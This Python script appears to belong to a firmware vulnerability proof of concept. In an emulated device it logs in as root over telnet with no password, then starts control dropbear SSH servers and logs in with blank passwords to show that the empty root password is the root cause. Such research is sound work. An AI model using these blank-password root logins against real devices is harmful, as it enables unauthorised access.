#!/usr/bin/env python3
"""control_poc.py — negative controls for B10-11, run inside the emulated device (after login_poc.py).

Same firmware, same rootfs, same dropbearmulti binary, same empty root password — only the command-line
switches of the dropbear server differ:

  A) dropbear WITHOUT -B            -> observed: the client IS prompted, and the empty password is STILL accepted
                                       (dropbear authenticates through PAM: pam_unix.so nullok)
  B) dropbear with -B but -w        -> observed: rejected ("root login rejected", "Max auth tries reached")

So -B only enables the prompt-less "none" method (see login_poc.py); the empty root password is the root cause.
The control servers are started from the unauthenticated telnet root shell (throw-away qcow2 overlay only) and
tested with the image's own ssh client (/usr/bin/dbclient), each password prompt answered with an empty line.

usage: control_poc.py --telnet-port 23312 --out-dir DIR [--host 127.0.0.1]
"""
import argparse
import json
import os
import re
import sys
import time

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from login_poc import TelnetClient, run_cmd, now  # noqa: E402

KEY = "/etc/dropbear/dropbear_rsa_host_key"


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--host", default="127.0.0.1")
    ap.add_argument("--telnet-port", type=int, required=True)
    ap.add_argument("--out-dir", required=True)
    a = ap.parse_args()
    os.makedirs(a.out_dir, exist_ok=True)
    raw = os.path.join(a.out_dir, "control_session.raw")
    tc = TelnetClient(a.host, a.telnet_port, raw)
    tc.wait(r"login:\s*$", 120)
    tc.send("root\r")
    tc.wait(r":~# ", 180)
    run_cmd(tc, "stty cols 200 rows 50", 60)
    out = {"t0": time.strftime("%Y-%m-%d %H:%M:%S"), "outputs": {}}

    def cmd(name, c, t=120):
        code, o = run_cmd(tc, c, t)
        out["outputs"][name] = {"cmd": c, "rc": code, "out": o}
        print("    %s $ %s\n%s" % (name, c, o), flush=True)
        return o

    # A) + B): control servers, same binary and host key as the systemd one
    cmd("stale", "kill $(cat /run/ctl-A.pid) $(cat /run/ctl-B.pid) 2>/dev/null; rm -f /run/ctl-?.pid; echo cleaned")
    cmd("start", "/usr/sbin/dropbear -p 127.0.0.1:2222 -r %s -P /run/ctl-A.pid" % KEY)             # A: no -B
    cmd("start_w", "/usr/sbin/dropbear -p 127.0.0.1:2223 -r %s -B -w -P /run/ctl-B.pid" % KEY)     # B: -B -w
    cmd("servers", "sleep 2; ps -ef 2>/dev/null | grep '[d]ropbear'")
    cmd("listen", "netstat -ltn | grep -E ':(2222|2223) '")

    for name, port, label in (("A_no_B", 2222, "A"), ("B_w", 2223, "B")):
        start = len(tc.clean())
        tag = "CTL%s" % label
        tc.send("dbclient -y -p %d root@127.0.0.1 'id; echo %s_LOGIN_OK'; echo %s_RC=$?\r" % (port, tag, tag))
        answered = 0
        end = time.time() + 120
        while time.time() < end:
            cur = tc.clean()[start:]
            if re.search(r"^" + tag + r"_RC=(\d+)", cur, re.M):
                break
            if cur.count("assword:") > answered:
                tc.send("\r")                      # blank password, exactly as in the attack
                answered += 1
            tc.pump(0.5)
        text = tc.clean()[start:]
        out["outputs"][name] = {"port": port, "password_prompts_answered_blank": answered, "transcript": text}
        print("    %s (port %d) blank answers sent=%d\n%s" % (name, port, answered, text), flush=True)

    cmd("journal", "journalctl --no-pager -o short 2>/dev/null | grep -E 'dropbear\\[[0-9]+\\]' | tail -n 40 | "
        "grep -vE 'Child connection|blank password|pam_unix' ; journalctl --no-pager -o short | grep -c 'pam_unix(dropbear:auth).*blank password' ")
    cmd("stop", "kill $(cat /run/ctl-A.pid) $(cat /run/ctl-B.pid) 2>/dev/null; rm -f /run/ctl-A.pid /run/ctl-B.pid; echo stopped")
    tc.send("exit\r")
    time.sleep(1)
    tc.raw_log.close()
    try:
        tc.s.close()
    except OSError:
        pass
    text = raw_read = open(raw, "rb").read().decode("utf-8", "replace")
    text = re.sub(r"\xff[\xfb\xfc\xfd\xfe].", "", text).replace("\r\r\n", "\n").replace("\r\n", "\n").replace("\r", "")
    open(os.path.join(a.out_dir, "control_session.txt"), "w", encoding="utf-8").write(text)
    os.remove(raw)
    a_txt = out["outputs"]["A_no_B"]["transcript"]
    b_txt = out["outputs"]["B_w"]["transcript"]
    out["verdict"] = {
        # success = the marker printed as its own output line (not the echoed command text)
        "A_no_B_login_ok": bool(re.search(r"^CTLA_LOGIN_OK\s*$", a_txt, re.M)),
        "B_w_login_ok": bool(re.search(r"^CTLB_LOGIN_OK\s*$", b_txt, re.M)),
    }
    json.dump(out, open(os.path.join(a.out_dir, "control_result.json"), "w"), indent=1)
    print("verdict:", out["verdict"], "(expected: A_no_B_login_ok=True, B_w_login_ok=False)")
    return 0 if (out["verdict"]["A_no_B_login_ok"] and not out["verdict"]["B_w_login_ok"]) else 1


if __name__ == "__main__":
    sys.exit(main())
